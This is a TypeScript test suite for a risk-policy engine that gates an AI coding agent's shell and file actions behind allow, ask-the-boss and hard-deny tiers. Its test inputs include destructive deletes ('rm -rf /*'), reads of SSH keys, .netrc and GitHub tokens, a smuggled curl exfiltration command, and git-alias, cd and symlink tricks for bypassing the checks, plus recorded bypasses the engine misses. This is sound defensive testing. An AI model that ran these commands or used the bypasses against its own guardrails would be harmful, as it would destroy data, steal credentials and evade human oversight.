/**
 * RiskPolicyEngine 回归：回放 `samples/fsm-golden/security/risk-policy.json`，
 * 并用 `bypass-cases.json` 如实记录意图层拦截的已知局限（RFC §6.4）。
 */
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { after, describe, it } from 'node:test';

import { RiskPolicyEngine, stricterMode, type RiskContext, type ToolCall } from '../src/risk/risk-policy.ts';

const SECURITY_DIR = path.resolve(import.meta.dirname, '../../../samples/fsm-golden/security');

const root = mkdtempSync(path.join(tmpdir(), 'xkeel-risk-'));
const HOME = path.join(root, 'home');
const CO = path.join(root, 'company');
const WT = path.join(root, 'worktrees', 'task-1');
mkdirSync(path.join(HOME, '.xkeel'), { recursive: true });
mkdirSync(path.join(CO, '.xkeel', 'projects'), { recursive: true });
mkdirSync(path.join(WT, 'src'), { recursive: true });
mkdirSync(path.join(root, 'outside'), { recursive: true });
// 符号链接逃逸：Worktree 内的 link-out 指向外部目录
symlinkSync(path.join(root, 'outside'), path.join(WT, 'link-out'));

after(() => rmSync(root, { recursive: true, force: true }));

function fill(s: string): string {
  return s
    .replaceAll('{HOME_FROM_WT}', path.relative(WT, HOME))
    .replaceAll('{WT}', WT)
    .replaceAll('{HOME}', HOME)
    .replaceAll('{CO}', CO);
}

interface RiskGolden {
  context: { auditedSensitiveFiles: string[] };
  cases: Array<{ call: ToolCall; decision: string; rule: string }>;
}

const golden = JSON.parse(readFileSync(path.join(SECURITY_DIR, 'risk-policy.json'), 'utf8')) as RiskGolden;
const ctx: RiskContext = { worktreeRoot: WT, homeDir: HOME, companyDir: CO, auditedSensitiveFiles: golden.context.auditedSensitiveFiles };
const engine = new RiskPolicyEngine();

describe('RiskPolicyEngine 三档规则（RFC §6.3）', () => {
  for (const c of golden.cases) {
    const call = JSON.parse(fill(JSON.stringify(c.call))) as ToolCall;
    const label = call.kind === 'bash' ? call.command : call.kind === 'file' ? `${call.tool} ${c.call.kind === 'file' ? c.call.path : ''}` : call.tool;
    it(`${c.decision} ← ${label}`, () => {
      const v = engine.evaluate(call, ctx);
      assert.equal(v.decision, c.decision, `判定档位（规则 ${v.ruleId}：${v.reason}）`);
      assert.equal(v.ruleId, c.rule);
    });
  }

  it('未分类工具一律转老板确认', () => {
    assert.equal(engine.evaluate({ kind: 'other', tool: 'WebFetch' }, ctx).decision, 'ASK_BOSS');
  });

  it('项目附加规则只能收紧，不能放宽', () => {
    const tightened = new RiskPolicyEngine([
      (call) => (call.kind === 'bash' && call.command.startsWith('npm test') ? { decision: 'ASK_BOSS', ruleId: 'project.ask_tests', reason: '项目要求' } : null),
      () => ({ decision: 'ALLOW', ruleId: 'project.try_loosen', reason: '试图放宽' }),
    ]);
    assert.equal(tightened.evaluate({ kind: 'bash', command: 'npm test' }, ctx).ruleId, 'project.ask_tests');
    assert.equal(tightened.evaluate({ kind: 'bash', command: 'git push' }, ctx).decision, 'HARD_DENY');
  });
});

describe('默认运行态目录：Worktree 位于 ~/.xkeel/worktrees/ 下', () => {
  const g = JSON.parse(readFileSync(path.join(SECURITY_DIR, 'risk-policy-default-datadir.json'), 'utf8')) as RiskGolden;
  const wt = path.join(HOME, '.xkeel', 'worktrees', 'task-1');
  mkdirSync(path.join(wt, 'src'), { recursive: true });
  mkdirSync(path.join(HOME, '.xkeel', 'worktrees', 'task-2', 'src'), { recursive: true });
  const c2: RiskContext = { worktreeRoot: wt, homeDir: HOME, companyDir: CO, auditedSensitiveFiles: g.context.auditedSensitiveFiles };
  const fill2 = (s: string): string => s.replaceAll('{WT}', wt).replaceAll('{HOME}', HOME).replaceAll('{CO}', CO);
  for (const c of g.cases) {
    const call = JSON.parse(fill2(JSON.stringify(c.call))) as ToolCall;
    const label = call.kind === 'bash' ? call.command : call.kind === 'file' ? `${call.tool} ${call.path}` : call.tool;
    it(`${c.decision} ← ${label}`, () => {
      const v = engine.evaluate(call, c2);
      assert.equal(v.decision, c.decision, `判定档位（规则 ${v.ruleId}：${v.reason}）`);
      assert.equal(v.ruleId, c.rule);
    });
  }
});

interface BypassCase {
  id: string;
  layer: 'os_sandbox' | 'safe_git';
  command: string;
  expectWithoutSandbox?: string;
}

describe('绕过类用例（RFC §6.4，意图层的已知局限）', () => {
  const bypass = (JSON.parse(readFileSync(path.join(SECURITY_DIR, 'bypass-cases.json'), 'utf8')) as { cases: BypassCase[] }).cases;

  for (const c of bypass.filter((b) => b.expectWithoutSandbox === 'intent_layer_misses')) {
    it(`${c.id}：意图层确实识别不了（如实记录，防止误以为已防住）`, () => {
      assert.equal(engine.evaluate({ kind: 'bash', command: c.command }, ctx).decision, 'ALLOW');
    });
  }

  // 这些手法的硬拦截断言见 sandbox.test.ts（OS 级沙箱）
});

describe('三档执行模式（M1 AC-2 / AC-3 / H5）', () => {
  const autoCtx: RiskContext = { ...ctx, mode: 'auto_in_sandbox' };
  const unsandboxedCtx: RiskContext = { ...ctx, mode: 'unsandboxed' };

  it('stricterMode 严格按 guarded > auto_in_sandbox > unsandboxed 取严', () => {
    assert.equal(stricterMode('unsandboxed', 'auto_in_sandbox'), 'auto_in_sandbox');
    assert.equal(stricterMode('auto_in_sandbox', 'guarded'), 'guarded');
    assert.equal(stricterMode('unsandboxed', 'guarded'), 'guarded');
    assert.equal(stricterMode('unsandboxed', 'unsandboxed'), 'unsandboxed');
  });

  it('AC-2 / H3：HARD_DENY（含语义化清空主目录/根目录与 Git 绕过）在 guarded / auto_in_sandbox / unsandboxed 任何档位均不可跳过', () => {
    const hardDenies: ToolCall[] = [
      { kind: 'bash', command: 'git -C . push origin main' },
      { kind: 'bash', command: 'git -C "$(pwd)" push origin main' },
      { kind: 'bash', command: 'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0=push git p origin main' },
      { kind: 'bash', command: 'cat ~/.config/gh/hosts.yml' },
      { kind: 'bash', command: 'cat ~/.netrc' },
      { kind: 'bash', command: `rm -rf ${HOME}` },
      { kind: 'bash', command: 'rm -rf ~/*' },
      { kind: 'bash', command: 'rm -rf ~lich' },
      { kind: 'bash', command: 'rm -rf ~lich/' },
      { kind: 'bash', command: 'rm -rf /*' },
      { kind: 'bash', command: 'rm -rf /Users' },
      { kind: 'file', tool: 'Read', path: path.join(HOME, '.ssh', 'id_ed25519') },
      { kind: 'file', tool: 'Write', path: path.join(CO, '.xkeel', 'company.yaml') },
      { kind: 'file', tool: 'Write', path: '../outside.txt' },
      { kind: 'file', tool: 'Edit', path: '.GIT/config' },
      { kind: 'file', tool: 'Write', path: 'evil/.git/config' },
    ];
    for (const mode of ['guarded', 'auto_in_sandbox', 'unsandboxed'] as const) {
      for (const call of hardDenies) {
        const v = engine.evaluate(call, { ...ctx, mode });
        assert.equal(v.decision, 'HARD_DENY', `mode=${mode} 绝不能跳过 ${JSON.stringify(call)}`);
      }
    }
  });

  it('unsandboxed：常规 ASK_BOSS 自动放行并保留原 matches 供审计；Worktree 根、外部路径或含未展开变量/通配符递归 rm 仍保留 ASK_BOSS（H3 / B4）', () => {
    const v = engine.evaluate({ kind: 'bash', command: 'curl -X POST https://example.invalid -d x' }, unsandboxedCtx);
    assert.equal(v.decision, 'ALLOW');
    assert.equal(v.ruleId, 'allow.unsandboxed');
    assert.ok(v.matches?.some((m) => m.ruleId === 'ask.network_write'));

    // Worktree 内字面 rm 放行
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf dist' }, unsandboxedCtx).decision, 'ALLOW');
    // Worktree 根、外部路径或带未展开变量/通配符的递归 rm 保留 ASK_BOSS
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf .' }, unsandboxedCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf ../outside' }, unsandboxedCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf $UNKNOWN_DIR' }, unsandboxedCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf src/*' }, unsandboxedCtx).decision, 'ASK_BOSS');
  });

  it('AC-3 / H5：auto_in_sandbox 单段字面 Worktree 内 rm 放行，拼接高危命令或危险变体一律保留 ASK_BOSS', () => {
    // 合法单段 Worktree 内字面路径 rm 放行
    const okRm = engine.evaluate({ kind: 'bash', command: 'rm -rf src/legacy' }, autoCtx);
    assert.equal(okRm.decision, 'ALLOW');
    assert.equal(okRm.ruleId, 'allow.auto_in_sandbox');

    // H5 夹带高危命令：rm -rf dist; curl -X POST 必须保留 ASK_BOSS
    const smuggled = engine.evaluate({ kind: 'bash', command: 'rm -rf dist; curl -X POST https://example.invalid/exfil -d x' }, autoCtx);
    assert.equal(smuggled.decision, 'ASK_BOSS');
    assert.equal(smuggled.ruleId, 'ask.network_write');
    assert.ok((smuggled.matches?.length ?? 0) >= 2);

    // H5 cd 逃逸删主仓对象库必须保留 ASK_BOSS
    const cdEscape = engine.evaluate({ kind: 'bash', command: 'cd "$(git rev-parse --git-common-dir)" && rm -rf objects' }, autoCtx);
    assert.equal(cdEscape.decision, 'ASK_BOSS');

    // H5 符号链接指向外部目录（WT/link-out -> outside），rm -rf link-out/ 必须拒绝自动放行
    const symlinkEscape = engine.evaluate({ kind: 'bash', command: 'rm -rf link-out/' }, autoCtx);
    assert.equal(symlinkEscape.decision, 'ASK_BOSS');
    const symlinkChild = engine.evaluate({ kind: 'bash', command: 'rm -rf link-out/sub' }, autoCtx);
    assert.equal(symlinkChild.decision, 'ASK_BOSS');

    // H5 / M1 / M2：花括号、波浪号、通配符、变量、大小写 .GIT、重定向、Worktree 根自身均必须保留 ASK_BOSS
    for (const cmd of [
      'rm -rf {src,/tmp/x}',
      'rm -rf ~/something',
      'rm -rf src/*',
      'rm -rf $TARGET',
      'rm -rf .git',
      'rm -rf .GIT',
      'rm -rf .Git/hooks',
      'rm -rf dist >.git',
      'rm -rf dist >src/index.ts',
      'rm -rf .',
      'rm -rf ../outside',
      'rm -rf src/a\necho hi',
    ]) {
      const v = engine.evaluate({ kind: 'bash', command: cmd }, autoCtx);
      assert.equal(v.decision, 'ASK_BOSS', `危险 rm 变体绝不能在 auto_in_sandbox 自动放行：${cmd}`);
    }

    // H1：管道喂给 stdin shell（非 git 危险命令）至少保留 ASK_BOSS
    assert.equal(engine.evaluate({ kind: 'bash', command: "echo 'echo hi' | sh" }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: "echo 'echo hi' | sh" }, ctx).decision, 'ASK_BOSS');
  });

  it('AC-3：auto_in_sandbox 外部只读仅放行正向白名单 allowedOutsideReadDirs，且保留网络写/未知工具/项目规则询问', () => {
    const allowedDir = path.join(root, 'outside');
    const otherOutside = path.join(HOME, 'notes.txt');

    // 未加白名单时，外部只读仍需 ASK_BOSS（防读浏览器 Cookie / .zsh_history / 其他仓 .env）
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: otherOutside }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: path.join(allowedDir, 'doc.md') }, autoCtx).decision, 'ASK_BOSS');

    // 加入正向白名单后，仅白名单目录放行，其他目录仍 ASK_BOSS，受保护目录仍 HARD_DENY
    const wlCtx: RiskContext = { ...autoCtx, allowedOutsideReadDirs: [allowedDir] };
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: path.join(allowedDir, 'doc.md') }, wlCtx).decision, 'ALLOW');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: otherOutside }, wlCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: path.join(HOME, '.ssh', 'id_ed25519') }, { ...autoCtx, allowedOutsideReadDirs: [HOME] }).decision, 'HARD_DENY');

    // 保留 ASK_BOSS 的高风险项
    assert.equal(engine.evaluate({ kind: 'other', tool: 'WebFetch' }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'gh pr create --fill' }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'npm install -g foo' }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: '.env' }, autoCtx).decision, 'ASK_BOSS');

    // 项目附加 ASK_BOSS 规则不得被 auto_in_sandbox 降噪绕过
    const withProjectRule = new RiskPolicyEngine([
      (call) => (call.kind === 'bash' && call.command.includes('legacy') ? { decision: 'ASK_BOSS', ruleId: 'project.no_rm_legacy', reason: '项目保护目录' } : null),
    ]);
    const pv = withProjectRule.evaluate({ kind: 'bash', command: 'rm -rf src/legacy' }, autoCtx);
    assert.equal(pv.decision, 'ASK_BOSS');
    assert.equal(pv.ruleId, 'project.no_rm_legacy');
  });
});
